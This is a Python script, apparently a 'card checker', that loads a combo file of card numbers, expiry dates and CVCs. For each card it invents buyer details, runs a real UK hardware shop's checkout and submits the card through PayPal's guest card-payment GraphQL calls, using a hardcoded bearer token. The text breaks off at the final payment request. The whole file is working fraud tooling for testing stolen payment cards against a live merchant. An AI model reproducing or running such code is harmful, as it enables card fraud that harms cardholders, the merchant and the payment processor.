import requests,random,string,bs4,base64
from bs4 import *
import time,uuid,json,re
import user_agent
import requests
import re
import time
import random
import re,json
import string
import base64
import email
import threading
from telebot import types
import requests, random, os, pickle, time, re
from bs4 import BeautifulSoup
from colorama import Fore
from getuseragent import UserAgent
G = "\033[92m" # Green
R = "\033[91m" # Red 
B = "\033[94m" # Blue 
Y = "\033[93m" # Yellow

s = requests.Session()

def generate_random_email(length=10):
    chars = string.ascii_lowercase + string.digits
    return ''.join(random.choice(chars) for _ in range(length)) + "@gmail.com"
    
file_path = input(f"{B}Enter Combo: ")

try:
    with open(file_path, "r") as file:
        lines = file.readlines()
except FileNotFoundError:
    print(f"{R}error file!")
    exit()

start_num = 0
for P in lines:
	P = P.replace('\n', '')
	if not P: continue

	start_num += 1

	try:
		n = P.split('|')[0]
		mm = P.split('|')[1]
		yy = P.split('|')[2]
		cvc = P.split('|')[3]
	except IndexError:
		continue

	if len(mm) == 1:
	   mm = f'0{mm}'
    
	if "20" not in yy:
		full_yy = f'20{yy}'
	else:
	    full_yy = yy
        
	paypal_expiry = f"{full_yy}-{mm}"
	def generate_full_name():
	    first_names = ["Ahmed", "Mohamed", "Fatima", "Zainab", "Sarah", "Omar", "Layla", "Youssef", "Nour", 
	                   "Hannah", "Yara", "Khaln"
	                   "ed", "Sara", "Lina", "Nada", "Hassan",
	                   "Amina", "Rania", "Hussein", "Maha", "Tarek", "Laila", "Abdul", "Hana", "Mustafa",
	                   "Leila", "Kareem", "Hala", "Karim", "Nabil", "Samir", "Habiba", "Dina", "Youssef", "Rasha",
	                   "Majid", "Nabil", "Nadia", "Sami", "Samar", "Amal", "Iman", "Tamer", "Fadi", "Ghada",
	                   "Ali", "Yasmin", "Hassan", "Nadia", "Farah", "Khalid", "Mona", "Rami", "Aisha", "Omar",
	                   "Eman", "Salma", "Yahya", "Yara", "Husam", "Diana", "Khaled", "Noura", "Rami", "Dalia",
	                   "Khalil", "Laila", "Hassan", "Sara", "Hamza", "Amina", "Waleed", "Samar", "Ziad", "Reem",
	                   "Yasser", "Lina", "Mazen", "Rana", "Tariq", "Maha", "Nasser", "Maya", "Raed", "Safia",
	                   "Nizar", "Rawan", "Tamer", "Hala", "Majid", "Rasha", "Maher", "Heba", "Khaled", "Sally"] 
	    last_names = ["Khalil", "Abdullah", "Alwan", "Shammari", "Maliki", "Smith", "Johnson", "Williams", "Jones", "Brown",
	                   "Garcia", "Martinez", "Lopez", "Gonzalez", "Rodriguez", "Walker", "Young", "White",
	                   "Ahmed", "Chen", "Singh", "Nguyen", "Wong", "Gupta", "Kumar",
	                   "Gomez", "Lopez", "Hernandez", "Gonzalez", "Perez", "Sanchez", "Ramirez", "Torres", "Flores", "Rivera",
	                   "Silva", "Reyes", "Alvarez", "Ruiz", "Fernandez", "Valdez", "Ramos", "Castillo", "Vazquez", "Mendoza",
	                   "Bennett", "Bell", "Brooks", "Cook", "Cooper", "Clark", "Evans", "Foster", "Gray", "Howard",
	                   "Hughes", "Kelly", "King", "Lewis", "Morris", "Nelson", "Perry", "Powell", "Reed", "Russell",
	                   "Scott", "Stewart", "Taylor", "Turner", "Ward", "Watson", "Webb", "White", "Young"]
	    
	    full_name = random.choice(first_names) + " " + random.choice(last_names)
	    first_name, last_name = full_name.split()
	    return first_name, last_name
	def generate_address():
	    cities = ["New York", "Los Angeles", "Chicago", "Houston", "Phoenix", "Philadelphia", "San Antonio", "San Diego", "Dallas", "San Jose"]
	    states = ["NY", "CA", "IL", "TX", "AZ", "PA", "TX", "CA", "TX", "CA"]
	    streets = ["Main St", "Park Ave", "Oak St", "Cedar St", "Maple Ave", "Elm St", "Washington St", "Lake St", "Hill St", "Maple St"]
	    zip_codes = ["10001", "90001", "60601", "77001", "85001", "19101", "78201", "92101", "75201", "95101"]
	
	    city = random.choice(cities)
	    state = states[cities.index(city)]
	    street_address = str(random.randint(1, 999)) + " " + random.choice(streets)
	    zip_code = zip_codes[states.index(state)]
	
	    return city, state, street_address, zip_code
	
	first_name, last_name = generate_full_name()
	city, state, street_address, zip_code = generate_address()
	def generate_random_account():
		name = ''.join(random.choices(string.ascii_lowercase, k=20))
		number = ''.join(random.choices(string.digits, k=4))
		return f"{name}{number}@gmail.com"
	acc = (generate_random_account())
	def num():
		number = ''.join(random.choices(string.digits, k=7))
		return f"303{number}"
	num = (num())
	headers = {
	    'Accept': '*/*',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Connection': 'keep-alive',
	    'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
	    'Origin': 'https://www.tcfixings.co.uk',
	    'Referer': 'https://www.tcfixings.co.uk/product/timco-index-timber-screws-67mm-x-60mm-box-of-50/10410',
	    'Sec-Fetch-Dest': 'empty',
	    'Sec-Fetch-Mode': 'cors',
	    'Sec-Fetch-Site': 'same-origin',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'X-Requested-With': 'XMLHttpRequest',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	data = {
	    'qty_box': '1',
	    'product_id': '10410',
	    'product_price': '4.3688',
	    'product_type': '1',
	    'product_unit': 'each',
	    'vatcode': '1.2',
	    'box_size': '0',
	    'multibox': '-1',
	    'special_offer_id': '',
	    'addToBasketMethod': 'Product Page',
	}
	
	response = s.post('https://www.tcfixings.co.uk/main/basket/add_to_basket/', cookies=s.cookies, headers=headers, data=data)
	
	
	headers = {
	    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Connection': 'keep-alive',
	    'Referer': 'https://www.tcfixings.co.uk/product/timco-index-timber-screws-67mm-x-60mm-box-of-50/10410',
	    'Sec-Fetch-Dest': 'document',
	    'Sec-Fetch-Mode': 'navigate',
	    'Sec-Fetch-Site': 'same-origin',
	    'Sec-Fetch-User': '?1',
	    'Upgrade-Insecure-Requests': '1',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	response = s.get('https://www.tcfixings.co.uk/checkout', cookies=s.cookies, headers=headers)
	
	headers = {
	    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Cache-Control': 'max-age=0',
	    'Connection': 'keep-alive',
	    'Content-Type': 'application/x-www-form-urlencoded',
	    'Origin': 'https://www.tcfixings.co.uk',
	    'Referer': 'https://www.tcfixings.co.uk/checkout-new',
	    'Sec-Fetch-Dest': 'document',
	    'Sec-Fetch-Mode': 'navigate',
	    'Sec-Fetch-Site': 'same-origin',
	    'Sec-Fetch-User': '?1',
	    'Upgrade-Insecure-Requests': '1',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	data = {
	    'fname': first_name,
	    'lname': last_name,
	    'phone': '50628429418',
	    'com_name': '',
	    'email1': generate_random_email(),
	    'email2': '',
	    'update_details': 'yes',
	}
	
	response = s.post(
	    'https://www.tcfixings.co.uk/main/checkout_new/setCustomerDetails',
	    cookies=s.cookies,
	    headers=headers,
	    data=data,
	)
	
	
	headers = {
	    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Connection': 'keep-alive',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	response = s.get('https://www.tcfixings.co.uk/checkout-new', cookies=s.cookies, headers=headers)
	
	
	
	headers = {
	    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Cache-Control': 'max-age=0',
	    'Connection': 'keep-alive',
	    'Content-Type': 'application/x-www-form-urlencoded',
	    'Origin': 'https://www.tcfixings.co.uk',
	    'Referer': 'https://www.tcfixings.co.uk/checkout-new',
	    'Sec-Fetch-Dest': 'document',
	    'Sec-Fetch-Mode': 'navigate',
	    'Sec-Fetch-Site': 'same-origin',
	    'Sec-Fetch-User': '?1',
	    'Upgrade-Insecure-Requests': '1',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	data = {
	    'delcontact_name': '',
	    'delcontact_phone': '',
	    'delcom_name': '',
	    'deladd_1': 'PO Box 10080',
	    'deladd_2': '',
	    'deladd_town': 'Melton Mowbray',
	    'deladd_county': 'Leicestershire',
	    'deladd_postcode': 'LE13 9EE',
	    'deladd_email': generate_random_email(),
	    'deladd_country': 'GB',
	    'same_billing_as_del': 'no',
	}
	
	response = s.post(
	    'https://www.tcfixings.co.uk/main/checkout_new/setDeliveryAddress',
	    cookies=s.cookies,
	    headers=headers,
	    data=data,
	)
	
	
	
	headers = {
	    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Connection': 'keep-alive',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	response = s.get('https://www.tcfixings.co.uk/checkout-new', cookies=s.cookies, headers=headers)
	
	
	
	
	headers = {
	    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Cache-Control': 'max-age=0',
	    'Connection': 'keep-alive',
	    'Content-Type': 'application/x-www-form-urlencoded',
	    'Origin': 'https://www.tcfixings.co.uk',
	    'Referer': 'https://www.tcfixings.co.uk/checkout-new',
	    'Sec-Fetch-Dest': 'document',
	    'Sec-Fetch-Mode': 'navigate',
	    'Sec-Fetch-Site': 'same-origin',
	    'Sec-Fetch-User': '?1',
	    'Upgrade-Insecure-Requests': '1',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	data = {
	    'delivery-option': 'CARRM48P|Royal Mail 48 Tracked 3-5 Working Days|3.75',
	    'txtreference': '',
	    'txtcomment': '',
	}
	
	response = s.post(
	    'https://www.tcfixings.co.uk/main/checkout_new/setDeliveryMethod',
	    cookies=s.cookies,
	    headers=headers,
	    data=data,
	)
	
	
	
	headers = {
	    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Connection': 'keep-alive',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	response = s.get('https://www.tcfixings.co.uk/checkout-new', cookies=s.cookies, headers=headers)
	
	
	
	headers = {
	    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Cache-Control': 'max-age=0',
	    'Connection': 'keep-alive',
	    'Content-Type': 'application/x-www-form-urlencoded',
	    'Origin': 'https://www.tcfixings.co.uk',
	    'Referer': 'https://www.tcfixings.co.uk/checkout-new',
	    'Sec-Fetch-Dest': 'document',
	    'Sec-Fetch-Mode': 'navigate',
	    'Sec-Fetch-Site': 'same-origin',
	    'Sec-Fetch-User': '?1',
	    'Upgrade-Insecure-Requests': '1',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	data = {
	    'billing_details': 'use_billing_address',
	}
	
	response = s.post(
	    'https://www.tcfixings.co.uk/main/checkout_new/setBillingMethod',
	    cookies=s.cookies,
	    headers=headers,
	    data=data,
	)
	
	
	
	headers = {
	    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Connection': 'keep-alive',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	response = s.get('https://www.tcfixings.co.uk/checkout-new', cookies=s.cookies, headers=headers)
	
	
	
	
	headers = {
	    'Accept': '*/*',
	    'Accept-Language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Connection': 'keep-alive',
	    'Origin': 'https://www.tcfixings.co.uk',
	    'Referer': 'https://www.tcfixings.co.uk/checkout-new',
	    'Sec-Fetch-Dest': 'empty',
	    'Sec-Fetch-Mode': 'cors',
	    'Sec-Fetch-Site': 'same-origin',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	response = s.post('https://www.tcfixings.co.uk/main/paypalNew/paypalsmartcheckoutclick', cookies=s.cookies, headers=headers)
	
	
	headers = {
	    'authority': 'www.paypal.com',
	    'accept': 'application/json',
	    'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'authorization': 'Bearer A21AAPFDbZCv7gvixOmyzKMjdbUwWTeB4dhK1UDkFMc0EZ_mBTPajZGkxYbrQKYQvkBgNYW0bXhFy-V4HBGbfZUd48EUjK8wg',
	    'content-type': 'application/json',
	    'origin': 'https://www.paypal.com',
	    'paypal-partner-attribution-id': '',
	    'prefer': 'return=representation',
	    'referer': 'https://www.paypal.com/',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-origin',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	}
	
	json_data = {
	    'purchase_units': [
	        {
	            'amount': {
	                'currency_code': 'GBP',
	                'value': '14.99',
	            },
	            'shipping': {
	                'name': {
	                    'full_name': f'{first_name} {last_name}',
	                },
	                'address': {
	                    'address_line_1': 'PO Box 10080',
	                    'address_line_2': '',
	                    'admin_area_1': 'Leicestershire',
	                    'admin_area_2': 'Melton Mowbray',
	                    'postal_code': 'LE13 9EE',
	                    'country_code': 'GB',
	                },
	            },
	            'shipping_preference': 'SET_PROVIDED_ADDRESS',
	        },
	    ],
	    'payment_source': {
	        'paypal': {
	            'name': {
	                'given_name': first_name,
	                'surname': last_name,
	            },
	            'email_address': generate_random_email(),
	            'phone': {
	                'phone_type': 'MOBILE',
	                'phone_number': {
	                    'national_number': '50628429418',
	                },
	            },
	            'address': {
	                'address_line_1': 'PO Box 10080',
	                'address_line_2': '',
	                'admin_area_1': 'Leicestershire',
	                'admin_area_2': 'Melton Mowbray',
	                'postal_code': 'LE13 9EE',
	                'country_code': 'GB',
	            },
	            'experience_context': {
	                'shipping_preference': 'SET_PROVIDED_ADDRESS',
	            },
	        },
	    },
	    'intent': 'CAPTURE',
	    'application_context': {},
	}
	
	response = s.post('https://www.paypal.com/v2/checkout/orders', cookies=s.cookies, headers=headers, json=json_data)
	order = (response.json()['id'])
	
	
	
	
	headers = {
	    'authority': 'www.paypal.com',
	    'accept': 'application/json',
	    'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/json',
	    'disable-set-cookie': 'true',
	    'origin': 'https://www.paypal.com',
	    'paypal-client-context': order,
	    'referer': 'https://www.paypal.com/',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-origin',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'x-app-name': 'smart-payment-buttons',
	}
	
	json_data = {
	    'query': '\n        query GetCheckoutDetails($orderID: String!) {\n            checkoutSession(token: $orderID) {\n                cart {\n                    billingType\n                    productCode\n                    intent\n                    paymentId\n                    billingToken\n                    amounts {\n                        total {\n                            currencyValue\n                            currencyCode\n                            currencyFormatSymbolISOCurrency\n                        }\n                    }\n                    supplementary {\n                        initiationIntent\n                    }\n                    category\n                }\n                flags {\n                    isChangeShippingAddressAllowed\n                }\n                payees {\n                    merchantId\n                    email {\n                        stringValue\n                    }\n                }\n            }\n        }\n        ',
	    'variables': {
	        'orderID': order,
	    },
	}
	
	response = s.post('https://www.paypal.com/graphql?GetCheckoutDetails', cookies=s.cookies, headers=headers, json=json_data)
	
	
	
	
	
	headers = {
	    'authority': 'www.paypal.com',
	    'accept': 'application/json',
	    'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/json',
	    'disable-set-cookie': 'true',
	    'origin': 'https://www.paypal.com',
	    'paypal-client-context': order,
	    'referer': 'https://www.paypal.com/',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-origin',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'x-app-name': 'smart-payment-buttons',
	}
	
	json_data = {
	    'query': '\n            mutation UpdateClientConfig(\n                $orderID : String!,\n                $fundingSource : ButtonFundingSourceType!,\n                $integrationArtifact : IntegrationArtifactType!,\n                $userExperienceFlow : UserExperienceFlowType!,\n                $productFlow : ProductFlowType!,\n                $buttonSessionID : String\n            ) {\n                updateClientConfig(\n                    token: $orderID,\n                    fundingSource: $fundingSource,\n                    integrationArtifact: $integrationArtifact,\n                    userExperienceFlow: $userExperienceFlow,\n                    productFlow: $productFlow,\n                    buttonSessionID: $buttonSessionID\n                )\n            }\n        ',
	    'variables': {
	        'orderID': order,
	        'fundingSource': 'card',
	        'integrationArtifact': 'PAYPAL_JS_SDK',
	        'userExperienceFlow': 'INLINE',
	        'productFlow': 'SMART_PAYMENT_BUTTONS',
	    },
	}
	
	response = s.post('https://www.paypal.com/graphql?UpdateClientConfig', cookies=s.cookies, headers=headers, json=json_data)
	
	
	
	
	headers = {
	    'authority': 'www.paypal.com',
	    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'referer': 'https://www.paypal.com/',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'iframe',
	    'sec-fetch-mode': 'navigate',
	    'sec-fetch-site': 'same-origin',
	    'sec-fetch-user': '?1',
	    'upgrade-insecure-requests': '1',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	}
	
	params = {
	    'token': order,
	    'sessionID': 'uid_67eafbeb96_mtq6mdi6ndm',
	    'buttonSessionID': 'uid_7bc5380dbb_mtq6mti6mdq',
	    'locale.x': 'en_GB',
	    'commit': 'true',
	    'style.submitButton.display': 'true',
	    'hasShippingCallback': 'false',
	    'env': 'production',
	    'country.x': 'GB',
	    'sdkMeta': 'eyJ1cmwiOiJodHRwczovL3d3dy5wYXlwYWwuY29tL3Nkay9qcz9jbGllbnQtaWQ9QWJqdlNjQjVpdGNTbTcyNmtLMVFLd1lzSFE1dFJSWGc0N2pkelBLVTFEZm9RMUZhT3NkQzNpbXBpd195X3FldGwySmVlTXZGcUlmZ1lVQmImY3VycmVuY3k9R0JQJmNvbXBvbmVudHM9YnV0dG9ucyxhcHBsZXBheSxnb29nbGVwYXkmaW50ZW50PWNhcHR1cmUmbG9jYWxlPWVuX0dCIiwiYXR0cnMiOnsiZGF0YS11aWQiOiJ1aWRfdmpnZ2hqYXV2bmN5dHJhaXNpbGRianp6d3F4ZHBuIn19',
	    'disable-card': '',
	}
	
	response = s.get('https://www.paypal.com/smart/card-fields', params=params, cookies=s.cookies, headers=headers)
	
	
	
	
	
	
	headers = {
	    'authority': 'www.paypal.com',
	    'accept': '*/*',
	    'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/json',
	    'origin': 'https://www.paypal.com',
	    'paypal-client-context': order,
	    'paypal-client-metadata-id': order,
	    'referer': f'https://www.paypal.com/smart/card-fields?token={order}&sessionID=uid_67eafbeb96_mtq6mdi6ndm&buttonSessionID=uid_7bc5380dbb_mtq6mti6mdq&locale.x=en_GB&commit=true&style.submitButton.display=true&hasShippingCallback=false&env=production&country.x=GB&sdkMeta=eyJ1cmwiOiJodHRwczovL3d3dy5wYXlwYWwuY29tL3Nkay9qcz9jbGllbnQtaWQ9QWJqdlNjQjVpdGNTbTcyNmtLMVFLd1lzSFE1dFJSWGc0N2pkelBLVTFEZm9RMUZhT3NkQzNpbXBpd195X3FldGwySmVlTXZGcUlmZ1lVQmImY3VycmVuY3k9R0JQJmNvbXBvbmVudHM9YnV0dG9ucyxhcHBsZXBheSxnb29nbGVwYXkmaW50ZW50PWNhcHR1cmUmbG9jYWxlPWVuX0dCIiwiYXR0cnMiOnsiZGF0YS11aWQiOiJ1aWRfdmpnZ2hqYXV2bmN5dHJhaXNpbGRianp6d3F4ZHBuIn19&disable-card=',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-origin',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'x-app-name': 'standardcardfields',
	    'x-country': 'GB',
	}
	
	json_data = {
	    'query': '\n              query (\n                $countryCode: CountryCodes,\n                $ecToken: String!\n              ) {\n                checkoutSession(token: $ecToken) {\n                  cart(country: $countryCode){\n                    totalAllowedOverCaptureAmount {\n                      currencyFormatSymbolISOCurrency\n                    }\n                  }\n                }\n              }\n        ',
	    'variables': {
	        'billingCountry': 'GB',
	        'ecToken': order,
	    },
	    'operationName': None,
	}
	
	response = s.post(
	    'https://www.paypal.com/graphql?total_allowed_overcapture_amount_gb',
	    cookies=s.cookies,
	    headers=headers,
	    json=json_data,
	)
	
	
	
	headers = {
	    'authority': 'www.paypal.com',
	    'accept': '*/*',
	    'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/json',
	    'origin': 'https://www.paypal.com',
	    'paypal-client-context': order,
	    'paypal-client-metadata-id': order,
	    'referer': f'https://www.paypal.com/smart/card-fields?token={order}&sessionID=uid_67eafbeb96_mtq6mdi6ndm&buttonSessionID=uid_7bc5380dbb_mtq6mti6mdq&locale.x=en_GB&commit=true&style.submitButton.display=true&hasShippingCallback=false&env=production&country.x=GB&sdkMeta=eyJ1cmwiOiJodHRwczovL3d3dy5wYXlwYWwuY29tL3Nkay9qcz9jbGllbnQtaWQ9QWJqdlNjQjVpdGNTbTcyNmtLMVFLd1lzSFE1dFJSWGc0N2pkelBLVTFEZm9RMUZhT3NkQzNpbXBpd195X3FldGwySmVlTXZGcUlmZ1lVQmImY3VycmVuY3k9R0JQJmNvbXBvbmVudHM9YnV0dG9ucyxhcHBsZXBheSxnb29nbGVwYXkmaW50ZW50PWNhcHR1cmUmbG9jYWxlPWVuX0dCIiwiYXR0cnMiOnsiZGF0YS11aWQiOiJ1aWRfdmpnZ2hqYXV2bmN5dHJhaXNpbGRianp6d3F4ZHBuIn19&disable-card=',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-origin',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
	    'x-app-name': 'standardcardfields',
	    'x-country': 'GB',
	}
	
	json_data = {
	    'query': '\n        mutation payWithCard(\n            $token: String!\n            $card: CardInput\n            $paymentToken: String\n            $phoneNumber: String\n            $firstName: String\n            $lastName: String\n            $shippingAddress: AddressInput\n            $billingAddress: AddressInput\n            $email: String\n            $currencyConversionType: CheckoutCurrencyConversionType\n            $installmentTerm: Int\n            $identityDocument: IdentityDocumentInput\n            $feeReferenceId: String\n        ) {\n            approveGuestPaymentWithCreditCard(\n                token: $token\n                card: $card\n                paymentToken: $paymentToken\n                phoneNumber: $phoneNumber\n                firstName: $firstName\n                lastName: $lastName\n                email: $email\n                shippingAddress: $shippingAddress\n                billingAddress: $billingAddress\n                currencyConversionType: $currencyConversionType\n                installmentTerm: $installmentTerm\n                identityDocument: $identityDocument\n                feeReferenceId: $feeReferenceId\n            ) {\n                flags {\n                    is3DSecureRequired\n                }\n                cart {\n                    intent\n                    cartId\n                    buyer {\n                        userId\n                        auth {\n                            accessToken\n                        }\n                    }\n                    returnUrl {\n                        href\n                    }\n                }\n                paymentContingencies {\n                    threeDomainSecure {\n                        status\n                        method\n                        redirectUrl {\n                            href\n                        }\n                        parameter\n                    }\n                }\n            }\n        }\n        ',
	    'variables': {
	        'token': order,
	        'card': {
	            'cardNumber': n,
	            'type': 'MASTER_CARD',
	            'expirationDate':paypal_expiry,
	            'postalCode': 'LE13 9EE',
	            'securityCode': cvc,
	        },
	        'firstName': first_name,
	        'lastName': last_name,
	        'billingAddress': {
	            'givenName': first_name,
	            'familyName': last_name,
	            'line1': 'PO Box 10080',
	            'line2': '',
	            'city': 'Melton Mowbray',
	            'state': 'Leicestershire',
	            'postalCode': 'LE13 9EE',
	            'country': 'GB',
	        },
	        'email': generate_random_email(),
	        'currencyConversionType': 'PAYPAL',
	    },
	    'operationName': None,
	}
	
	response = s.post(
	    'https://www.paypal.com/graphql?fetch_credit_form_submit',
